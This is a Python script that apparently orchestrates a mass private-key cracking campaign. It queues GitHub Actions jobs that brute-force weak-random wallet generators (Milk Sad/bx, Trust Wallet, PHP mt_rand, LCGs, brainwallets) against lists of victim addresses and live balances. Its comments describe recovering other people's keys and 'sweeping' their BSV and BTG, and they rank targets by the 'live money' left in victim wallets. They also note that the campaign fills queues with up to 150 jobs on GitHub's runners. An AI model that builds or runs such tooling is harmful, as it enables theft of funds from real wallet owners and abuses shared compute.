#!/usr/bin/env python3
"""Windows port of lcg_feed.py + gh_watch.sh.

- Rebuilds the successful-run coverage ledger from the existing runs.log plus
  the logs of every GitHub Actions run we have not seen yet.
- Dispatches gaps for the TASKS list until 20 scan jobs are queued/running.
- Appends any match lines to hunt/github/matches.txt.

Run detached:  pythonw feed.py
"""
import json, os, re, time, datetime, io, zipfile, urllib.request, urllib.error

ROOT = r"C:\opt\crypto"
REPO = "888LuckyCoin/crypto-hunt"
WF = "scan.yml"
TOKEN = os.environ.get("GH_TOKEN") or open(os.path.join(ROOT, "tools", "win", "gh_token.txt")).read().strip()
BASE = os.path.join(ROOT, "hunt", "github")
STATE = os.path.join(BASE, "lcg_state_win.json")
LOG = os.path.join(BASE, "lcg_cover_win.log")
RUNS = os.path.join(BASE, "runs.log")
SEEN = os.path.join(BASE, "seen_win.txt")
GHDIR = os.path.join(BASE, "ghlogs")
MATCHES = os.path.join(BASE, "matches.txt")
MAXQ = 150
PENDING_TTL = 75 * 60

FULL = 4_294_967_296
WIN_LO, WIN_HI = 1_200_000_000, 1_800_000_000

# While a priority mode is unfinished, all runner slots are reserved for it.
# The 7,561 seeds phpco1 found at offset 0 are far short of Milk Sad's 10,573
# unique PHP seeds; the missing ~3,000 are almost all at key index 1, so a
# single-offset sweep (MT_OFF=32) recovers them 16x faster than phpco16.
# Single-key sweeps at increasing key index, ordered by how many of the
# missing PHP seeds they hold (offset 1: 72%, 3: 14%, 2: 5%, 5: 3% ...).
# MT_OFF = 32 * key_index.
PRIORITY_MODES = ("phpco1x32", "phpco1x96", "phpco1x64", "phpco1x160",
                   "phpco1x128", "phpco1x224", "phpco1x192", "phpco1x288",
                   "phpco1x256", "phpco1x320", "phpco1x352", "phpco1x480")

TASKS = [
    # Single key at key index 1..15 of every seed.  Recovers the ~3,000 PHP
    # seeds (incl. the 14 funded BSV = $1.75) that offset 0 missed.  One
    # key/seed => a full 2^32 sweep is ~1 h, 16x cheaper than phpco16.
    ("phpco1x32", "32", "victim_phpold.pfx8", 0, FULL, 32_000_000),
    ("phpco1x96", "32", "victim_phpold.pfx8", 0, FULL, 32_000_000),
    ("phpco1x64", "32", "victim_phpold.pfx8", 0, FULL, 32_000_000),
    ("phpco1x160", "32", "victim_phpold.pfx8", 0, FULL, 32_000_000),
    ("phpco1x128", "32", "victim_phpold.pfx8", 0, FULL, 32_000_000),
    ("phpco1x224", "32", "victim_phpold.pfx8", 0, FULL, 32_000_000),
    ("phpco1x192", "32", "victim_phpold.pfx8", 0, FULL, 32_000_000),
    ("phpco1x288", "32", "victim_phpold.pfx8", 0, FULL, 32_000_000),
    ("phpco1x256", "32", "victim_phpold.pfx8", 0, FULL, 32_000_000),
    ("phpco1x320", "32", "victim_phpold.pfx8", 0, FULL, 32_000_000),
    ("phpco1x352", "32", "victim_phpold.pfx8", 0, FULL, 32_000_000),
    ("phpco1x480", "32", "victim_phpold.pfx8", 0, FULL, 32_000_000),
    # --- cheap modes first: a full 2^32 sweep is ~1-2 h each on 20 runners ---
    # --- highest value: recover the keys of EVERY Milk Sad PHPCoinAddress
    # victim, not just the ones currently funded.  union_full has BTC/BCH/
    # DOGE but *not* BSV/BTG, so fork balances can only be found by
    # targeting the victim hash160 set.  A full 2^32 sweep of the exact
    # stream finds each seed; phpco16 covers the 16 keys (512 bytes) a seed
    # emits, exactly matching Milk Sad's 2^41 byte-candidate search.
    # Fast pass: the first generated key (offset 0) is the funded one for
    # ~all seeds (the 1.67 addresses/seed ratio is compressed+uncompressed
    # of a single key), so a 1-key pass is 4x cheaper than phpco4.
    # Highest known unclaimed value: phpco1 offset 0 targets all 17,691
    # PHPCoinAddress victims, of which 178 are known funded (94M sat BTG +
    # 23M sat BSV).  A full 2^32 sweep is ~134 jobs; 41% is already done.
    # Trust Wallet MT19937 -> BIP32 master key (no derivation).  Holds the
    # 12W54 key: 23.55M sat BTG + 11.74M sat BSV on the same hash160.
    # 92/96 known ec-new victims are 192-bit entropy, i.e. a 24-byte BIP32
    # seed, so eb=24 is the high-probability pass; 16/32/256 follow.
    # 12W54 WAS FOUND in the eb=256 pass (seed 260757357, key
    # 7770a18e...) and swept: 0.11735017 BSV + 0.23525900 BTG.  The three
    # remaining TW victims (15KJzn, 1KaX3z, 1NFQgu) are verified empty on
    # all five chains, so twmk is now low value and phpco1 leads.
    # phpco1 (offset 0) is 100 % and found 7,158 seeds, but the LIVE money
    # sits at offsets 1-15 of seeds whose offset-0 address was never a
    # victim.  A live-balance scan of all 17,691 PHPCoinAddress victims
    # found 14 funded BSV (0.1187 BSV ≈ $1.75) + 150 funded BTG (0.1436
    # BTG ≈ $0.034) — bigger than 12W54.  phpco16 (all 16 keys per seed)
    # recovers every one of them.
    ("phpco16", "32", "victim_phpold.pfx8", 0, FULL, 32_000_000),
    ("phpco1", "32", "victim_phpold.pfx8", 0, FULL, 32_000_000),
    ("twmk", "256", "victim_tw.pfx8", 0, FULL, 20_000_000),
    ("twmk", "32", "victim_tw.pfx8", 0, FULL, 20_000_000),
    ("twmk", "16", "victim_tw.pfx8", 0, FULL, 20_000_000),
    ("twmk", "24", "victim_tw.pfx8", 0, FULL, 20_000_000),
    # minstd/direct: its two known targets (52.82M and 3.35M sat BTG) are
    # already recovered and swept, so it now only hunts unknown victims.
    ("lcg48271A_direct", "32", "victim_minstd.pfx8", 0, FULL, 32_000_000),
    ("phpcon1", "32", "victim_phpnew.pfx8", 0, FULL, 32_000_000),
    # Then cover offsets 1-3 in case some wallet used a later key.
    ("phpco4", "32", "victim_phpold.pfx8", 0, FULL, 32_000_000),
    ("phpcon4", "32", "victim_phpnew.pfx8", 0, FULL, 32_000_000),
    # --- brainwallets: dictionary and timestamp phrases hashed to a key.
    # targets/words.txt is the curated 394k brainwallet list.  Scan both the
    # live UTXO set (BTC/BCH/DOGE) and the published victim set (recovers
    # keys whose BTC was swept but fork balances may remain).
    ("words", "32", "", 0, 1, 1),
    ("wordsd", "32", "", 0, 1, 1),
    ("words", "32", "victim_bw1.pfx8", 0, 1, 1),
    ("wordsd", "32", "victim_bw2.pfx8", 0, 1, 1),
    ("shat", "32", "", WIN_LO, WIN_HI, 20_000_000),
    ("shatd", "32", "", WIN_LO, WIN_HI, 20_000_000),
    ("shath", "32", "", WIN_LO, WIN_HI, 20_000_000),
    ("shatms", "32", "", WIN_LO, WIN_HI, 20_000_000),
    ("shatf", "32", "", WIN_LO, WIN_HI, 20_000_000),
    # Thorough pass over all 16 keys (512 bytes) a seed emits.
    ("phpco16", "32", "victim_phpold.pfx8", 0, FULL, 2_000_000),
    ("phpcon16", "32", "victim_phpnew.pfx8", 0, FULL, 2_000_000),
    # Other weak-PRNG victim sets.  These recover swept-on-BTC wallets whose
    # BCH/BSV/BTG/DOGE balances may still be unclaimed.
    ("bip32", "32", "victim_bx.pfx8", 0, FULL, 2_000_000),
    # Cheap unix-timestamp window: if the site called mt_srand(time())
    # explicitly the seed equals the timestamp and this finds it in ~9% of
    # the space.  If the library auto-seeded, only the full sweep works.
    ("phpco16", "32", "victim_phpold.pfx8", 1_350_000_000, 1_580_000_000, 2_000_000),
    ("phpcon16", "32", "victim_phpnew.pfx8", 1_460_000_000, 1_600_000_000, 2_000_000),
    # Finish the phone's partial md5-hex sweep.
    ("md5th", "16", "", WIN_LO, WIN_HI, 5_000_000),
    # bx seed -> bx hd-new (BIP32 master from 32 MT bytes); BTC-only and
    # all-coin-type paths (0/3/145/236/156 + BTC/BTG segwit).
    ("bip32", "32", "", 0, FULL, 5_000_000),
    ("bip32all", "32", "victim_bx.pfx8", 0, FULL, 5_000_000),
    # Raw key = MT bytes (bx ec-new / ec-to-wif), and HMAC master form.
    ("direct", "32", "", 0, FULL, 5_000_000),
    ("masterkey", "32", "", 0, FULL, 5_000_000),
    # Trust Wallet LSB consumption (CVE-2023-31290) is covered by twmk above;
    # the old mtlow_* variants were cancelled (they clogged the runner queue).
    # PHP mt_rand / MT_RAND_PHP wallet generators.
    ("php16", "16", "", WIN_LO, WIN_HI, 5_000_000),
    ("php32", "32", "", WIN_LO, WIN_HI, 5_000_000),
    ("php_direct", "32", "", 0, FULL, 5_000_000),
    ("php16all44", "16", "", WIN_LO, WIN_HI, 5_000_000),
    ("php31", "32", "", WIN_LO, WIN_HI, 5_000_000),
    ("php31b", "32", "", WIN_LO, WIN_HI, 5_000_000),
    # CPython random.seed(time()) one-liners.
    ("pydirect", "32", "", 0, FULL, 5_000_000),
    ("pydirectbe", "32", "", 0, FULL, 5_000_000),
    ("pymaster", "32", "", 0, FULL, 5_000_000),
    ("pysha256", "32", "", 0, FULL, 5_000_000),
    ("pyrandint", "32", "", 0, FULL, 5_000_000),
    ("pyrandom", "32", "", 0, FULL, 5_000_000),
    # Timestamp hashes used directly as keys.
    ("md5r", "16", "", WIN_LO, WIN_HI, 5_000_000),
    ("md5rh", "16", "", WIN_LO, WIN_HI, 5_000_000),
    ("sha1t", "16", "", WIN_LO, WIN_HI, 5_000_000),
    ("sha1th", "16", "", WIN_LO, WIN_HI, 5_000_000),
    ("sha512t", "16", "", WIN_LO, WIN_HI, 5_000_000),
    ("sha512th", "16", "", WIN_LO, WIN_HI, 5_000_000),
    # Trezor-crypto LCG / glibc / Java Random families.
    ("lcg16807A_direct", "16", "victim_direct.pfx8", WIN_LO, WIN_HI, 120_000_000),
    ("lcg16807A16", "16", "", WIN_LO, WIN_HI, 5_000_000),
    ("lcg16807B16", "16", "", WIN_LO, WIN_HI, 5_000_000),
    ("glibcA16", "16", "", WIN_LO, WIN_HI, 5_000_000),
    ("glibcB16", "16", "", WIN_LO, WIN_HI, 5_000_000),
    ("java16", "16", "", WIN_LO, WIN_HI, 5_000_000),
    ("lcg16807A32", "32", "", WIN_LO, WIN_HI, 5_000_000),
    ("lcg16807B32", "32", "", WIN_LO, WIN_HI, 5_000_000),
    ("glibcA32", "32", "", WIN_LO, WIN_HI, 5_000_000),
    ("glibcB32", "32", "", WIN_LO, WIN_HI, 5_000_000),
    ("java32", "32", "", WIN_LO, WIN_HI, 5_000_000),
    ("lcg48271A16", "16", "", WIN_LO, WIN_HI, 5_000_000),
    ("lcg48271B16", "16", "", WIN_LO, WIN_HI, 5_000_000),
    ("lcg16807A16", "16", "", 0, WIN_LO, 5_000_000),
    ("lcg16807A16", "16", "", WIN_HI, 2_147_483_648, 5_000_000),
    ("lcg16807B16", "16", "", 0, WIN_LO, 5_000_000),
    ("lcg16807B16", "16", "", WIN_HI, 2_147_483_648, 5_000_000),
    ("lcg16807A16all44", "16", "", WIN_LO, WIN_HI, 5_000_000),
    ("lcg16807B16all44", "16", "", WIN_LO, WIN_HI, 5_000_000),
    ("glibcA16all44", "16", "", WIN_LO, WIN_HI, 5_000_000),
    ("glibcB16all44", "16", "", WIN_LO, WIN_HI, 5_000_000),
    # Microsoft CRT rand() and .NET System.Random (C / C# wallet apps on
    # Windows).  Raw-key variants first; 12-word BIP39 after.
    ("msvc", "32", "", 0, FULL, 5_000_000),
    ("net", "32", "", 0, FULL, 5_000_000),
    ("msvc39", "16", "", 0, FULL, 5_000_000),
    ("net39", "16", "", 0, FULL, 5_000_000),
    # --- expensive: BIP39 PBKDF2, but now over all five coin-type paths.
    # Milk Sad / libbitcoin bx: 16/24/32-byte entropy.  all = BIP44 coin
    # types 0/3/145/236/156 plus BIP49/84 for BTC and BTG.
    ("bip39all", "32", "victim_bx.pfx8", 0, FULL, 5_000_000),
    ("bip39all", "16", "victim_bx.pfx8", 0, FULL, 5_000_000),
    ("bip39all", "24", "victim_bx.pfx8", 0, FULL, 5_000_000),
]


def log(msg):
    line = "%s %s" % (datetime.datetime.now(datetime.UTC).strftime("%Y-%m-%dT%H:%M:%SZ"), msg)
    print(line, flush=True)
    try:
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(line + "\n")
    except Exception:
        pass


def api(path, body=None, raw=False):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(
        "https://api.github.com/repos/%s%s" % (REPO, path),
        data=data,
        method="POST" if body is not None else "GET",
        headers={
            "Authorization": "Bearer " + TOKEN,
            "Accept": "application/vnd.github+json",
            "User-Agent": "hunt-pc",
            "Content-Type": "application/json",
            "X-GitHub-Api-Version": "2022-11-28",
        },
    )
    with urllib.request.urlopen(req, timeout=120) as r:
        b = r.read()
    if raw:
        return b
    return json.loads(b.decode() or "{}") if b else {}


def load_state():
    if os.path.exists(STATE):
        try:
            return json.load(open(STATE))
        except Exception:
            pass
    return {"pending": {}}


def save_state(s):
    tmp = STATE + ".tmp"
    with open(tmp, "w") as f:
        json.dump(s, f, indent=1)
    os.replace(tmp, STATE)


def outstanding():
    # Match by workflow path, not run name: custom run-name values (e.g.
    # "phpco1 512000000 ...") are no longer "scan".
    n = 0
    for p in (1, 2, 3):
        d = api("/actions/runs?per_page=100&page=%d" % p)
        for r in d.get("workflow_runs", []):
            path = r.get("path") or ""
            if (path.endswith("/scan.yml") or r.get("name") == "scan") \
                    and r.get("status") in ("queued", "in_progress"):
                n += 1
    return n


def _add(out, txt):
    for blk in re.split(r"### run ", txt)[1:] or [txt]:
        m = re.search(r"mode=(\S+) start=(\d+) count=(\d+)(?: eb=(\d+))?(?: pfx=(\S*))?", blk)
        if not m:
            continue
        rc = re.search(r"rc=(\d+)", blk)
        if not rc or rc.group(1) != "0":
            continue
        mode, s, c = m.group(1), int(m.group(2)), int(m.group(3))
        eb = int(m.group(4) or 0)
        pfx = m.group(5) or ""
        # NOTE: scan.yml redirects mtlow* flood runs to twmk/victim_tw eb=24,
        # but the ledger line is echoed before the redirect and the pre-fix
        # flood used the wrong derivation (32-byte).  Do NOT credit those
        # runs to twmk: the local feeder does a clean full 0..2^32 twmk/24
        # sweep instead, while the remote flood happens to cover the top of
        # the same space.  Their union is the whole seed space.
        out.setdefault((mode, eb, pfx), []).append((s, s + c))


def successful():
    out = {}
    if os.path.exists(RUNS):
        _add(out, open(RUNS, errors="replace").read())
    if os.path.isdir(GHDIR):
        for rid in os.listdir(GHDIR):
            d = os.path.join(GHDIR, rid)
            if not os.path.isdir(d):
                continue
            try:
                txt = ""
                for dirpath, _dirnames, filenames in os.walk(d):
                    for fn in filenames:
                        fp = os.path.join(dirpath, fn)
                        try:
                            txt += open(fp, errors="replace").read() + "\n"
                        except Exception:
                            pass
                _add(out, txt)
            except Exception:
                pass
    merged = {}
    for key, iv in out.items():
        iv.sort()
        m = []
        for a, b in iv:
            if m and a <= m[-1][1]:
                m[-1] = (m[-1][0], max(m[-1][1], b))
            else:
                m.append((a, b))
        merged[key] = m
    return merged


def gaps(task, done):
    mode, eb, pfx, lo, hi, chunk = task
    iv = done.get((mode, int(eb), pfx), [])
    pos = lo

    def emit(a, b):
        x = a
        while x < b:
            yield x, min(chunk, b - x)
            x += chunk

    for a, b in iv:
        if b <= pos or a >= hi:
            continue
        if a > pos:
            yield from emit(pos, a)
        pos = max(pos, b)
    if pos < hi:
        yield from emit(pos, hi)


def dispatch(task, start, count):
    mode, eb, pfx, lo, hi, chunk = task
    api("/actions/workflows/%s/dispatches" % WF,
        {"ref": "main", "inputs": {"mode": mode, "start": str(start),
                                   "count": str(count), "eb": eb, "pfx": pfx}})


def fetch_logs_once():
    """Download logs for completed scan runs we have not seen; append to runs.log."""
    seen = set()
    if os.path.exists(SEEN):
        seen = set(x.strip() for x in open(SEEN) if x.strip())
    os.makedirs(GHDIR, exist_ok=True)
    new = 0
    runs = []
    for p in range(1, 16):
        d = api("/actions/runs?per_page=100&page=%d" % p)
        batch = d.get("workflow_runs", [])
        runs.extend(batch)
        if len(batch) < 100:
            break
    todo = []
    for r in runs:
        path = r.get("path") or ""
        if not (path.endswith("/scan.yml") or r.get("name") == "scan"):
            continue
        if r.get("status") != "completed":
            continue
        rid = str(r["id"])
        if rid in seen:
            continue
        todo.append(r)

    def work(r):
        rid = str(r["id"])
        b = api("/actions/runs/%s/logs" % rid, raw=True)
        d = os.path.join(GHDIR, rid)
        os.makedirs(d, exist_ok=True)
        z = zipfile.ZipFile(io.BytesIO(b))
        z.extractall(d)
        txt = ""
        for dirpath, _dirnames, filenames in os.walk(d):
            for fn in filenames:
                fp = os.path.join(dirpath, fn)
                try:
                    txt += open(fp, errors="replace").read() + "\n"
                except Exception:
                    pass
        lines = []
        for ln in txt.splitlines():
            m = re.search(r"mode=\S+ start=\d+ count=\d+(?: eb=\d+)?(?: pfx=\S*)?", ln)
            if m:
                lines.append(m.group(0))
                continue
            m = re.search(r"\brc=(\d+)", ln)
            if m:
                lines.append("rc=" + m.group(1))
                continue
            m = re.search(r"\bmatches:\s*(\d+)", ln)
            if m:
                lines.append("matches: " + m.group(1))
        block = "### run %s %s %s\n%s\n" % (
            rid, r.get("conclusion"), r.get("created_at"),
            "\n".join(sorted(set(lines))))
        mpfx = ""
        mm = re.search(r"mode=\S+ start=\d+ count=\d+(?: eb=\d+)?(?: pfx=(\S*))?", txt)
        if mm and mm.group(1):
            mpfx = mm.group(1)
        # Every match is a recovered private key.  For victim_* targets a
        # match means we reproduced a known weak wallet; for live-UTXO
        # targets it is an immediate funded hit.  Keep them all and let the
        # balance verifier decide.  Prefix with the pfx so the source set is
        # recoverable from matches.txt.
        matchlines = []
        for ln in txt.splitlines():
            s = re.sub(r"^\S+Z\s+", "", ln.strip())
            if "\t" in s and re.search(r"\t[0-9a-fA-F]{64}\t", s):
                matchlines.append(("pfx=%s\t" % mpfx if mpfx else "") + s)
        return rid, block, matchlines

    if todo:
        from concurrent.futures import ThreadPoolExecutor, as_completed
        with ThreadPoolExecutor(max_workers=12) as ex:
            futs = {ex.submit(work, r): r for r in todo}
            for fut in as_completed(futs):
                r = futs[fut]
                rid = str(r["id"])
                try:
                    rid, block, matchlines = fut.result()
                    with open(RUNS, "a", encoding="utf-8") as f:
                        f.write(block)
                    for ln in matchlines:
                        with open(MATCHES, "a", encoding="utf-8") as f:
                            f.write(ln + "\n")
                    with open(SEEN, "a") as f:
                        f.write(rid + "\n")
                    new += 1
                except urllib.error.HTTPError as e:
                    if e.code == 404:
                        with open(SEEN, "a") as f:
                            f.write(rid + "\n")
                    else:
                        log("logerr %s HTTP %s" % (rid, e.code))
                except Exception as e:
                    log("logerr %s %s" % (rid, type(e).__name__))
    if new:
        log("fetched %d new run logs" % new)
    return new


def ledger_summary(done):
    parts = []
    for task in TASKS:
        mode, eb, pfx, lo, hi, chunk = task
        iv = done.get((mode, int(eb), pfx), [])
        cov = 0
        for a, b in iv:
            cov += max(0, min(b, hi) - max(a, lo))
        pct = 100.0 * cov / (hi - lo) if hi > lo else 100.0
        label = mode + ("/eb" + eb if (mode.startswith("bip39") or mode.startswith("twmk")) else "")
        parts.append("%s%s=%.1f%%" % (label, ("/" + pfx) if pfx else "", min(pct, 100.0)))
    return " ".join(parts)


_last_fetch = 0.0
_done_cache = None
_active_cache = None
_active_at = 0.0


def active_pairs():
    """(mode, start) of every scan run currently queued/in_progress.

    Used to suppress re-dispatching a range that is already on GitHub but
    whose pending-TTL has expired while it waits in the queue.  Without this
    the feeder duplicates long-queued ranges and wastes runner slots.
    """
    global _active_cache, _active_at
    now = time.time()
    if _active_cache is not None and now - _active_at < 60:
        return _active_cache
    out = set()
    try:
        for p in range(1, 6):
            d = api("/actions/runs?per_page=100&page=%d" % p)
            for r in d.get("workflow_runs", []):
                if not (r.get("path") or "").endswith("/" + WF):
                    continue
                if r.get("status") not in ("queued", "in_progress"):
                    continue
                nm = r.get("name") or ""
                parts = nm.split()
                if len(parts) >= 2 and parts[1].isdigit():
                    out.add((parts[0], int(parts[1])))
            if len(d.get("workflow_runs", [])) < 100:
                break
    except Exception:
        pass
    _active_cache = out
    _active_at = now
    return out


def main_once():
    global _last_fetch, _done_cache
    s = load_state()
    now = time.time()
    for k in [k for k, t in s["pending"].items() if now - t > PENDING_TTL]:
        del s["pending"][k]
    if _done_cache is None or now - _last_fetch >= 300:
        fetch_logs_once()
        _done_cache = successful()
        _last_fetch = now
    done = _done_cache
    n = outstanding()
    log("outstanding=%d | %s" % (n, ledger_summary(done)))
    # Priority: while the phpco16 live-money sweep is unfinished, reserve all
    # runner slots for it (its 14 BSV victims are the only non-dust prize).
    ptasks = TASKS
    for cand in TASKS:
        if cand[0] in PRIORITY_MODES:
            m, eb, pfx, lo, hi, ch = cand
            cov = 0
            for a, b in done.get((m, int(eb), pfx), []):
                cov += max(0, min(b, hi) - max(a, lo))
            if hi > lo and cov / (hi - lo) < 0.999:
                ptasks = [cand]
                break
    act = active_pairs()
    while n < MAXQ:
        job = None
        for task in ptasks:
            mode, eb, pfx, lo, hi, chunk = task
            for a, b in gaps(task, done):
                if (mode, a) in act:
                    continue
                key = "%s|%s|%s|%d" % (mode, eb, pfx, a)
                if key in s["pending"]:
                    continue
                job = (task, a, b, key)
                break
            if job:
                break
        if not job:
            log("all gaps dispatched (outstanding=%d); idle" % n)
            break
        task, st, c, key = job
        try:
            dispatch(task, st, c)
            s["pending"][key] = now
            save_state(s)
            n += 1
            log("dispatched %s pfx=%s start=%d count=%d (outstanding %d)" % (task[0], task[2] or "-", st, c, n))
        except urllib.error.HTTPError as e:
            log("dispatch HTTP %s %s" % (e.code, e.read()[:200]))
            time.sleep(10)
        except Exception as e:
            log("dispatch error %s %s" % (type(e).__name__, e))
            time.sleep(5)
    save_state(s)


if __name__ == "__main__":
    import sys
    log("=== PC feeder start ===")
    if "--once" in sys.argv:
        main_once()
    else:
        while True:
            try:
                main_once()
            except Exception as e:
                log("loop error %s %s" % (type(e).__name__, e))
            time.sleep(20)
